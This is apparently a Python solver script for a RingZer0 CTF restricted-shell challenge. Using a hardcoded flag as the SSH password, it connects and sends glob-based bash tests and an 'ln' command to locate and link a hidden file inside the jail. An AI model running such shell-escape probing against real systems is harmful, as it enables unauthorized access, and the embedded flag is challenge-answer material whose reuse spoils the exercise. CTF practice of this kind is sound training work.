#!/usr/bin/env python3
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_some(ch, sec=4):
    end = time.time() + sec
    out = ""
    while time.time() < end:
        while ch.recv_ready():
            out += ch.recv(8192).decode("utf-8", "replace")
            end = time.time() + 0.5
        time.sleep(0.05)
    return out


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    ch = client.invoke_shell(term="vt100", width=180, height=60)
    print(read_some(ch, 3), end="")
    tests = [
        "[[ -a A ]]",
        "[[ -a [a-z][a-z][a-z][a-z].[a-z][a-z][a-z] ]]",
        "[[ -r A ]]",
        "[[ -r [a-z][a-z][a-z][a-z].[a-z][a-z][a-z] ]]",
        "ln [a-z][a-z][a-z][a-z].[a-z][a-z][a-z] A",
        "[[ -a A ]]",
    ]
    for line in tests:
        ch.sendall(line + "\n")
        out = read_some(ch, 4)
        print(f"LINE={line!r} OUT={out.replace(chr(13),'').replace(chr(10),'|')}")
    ch.close()
    client.close()


if __name__ == "__main__":
    main()
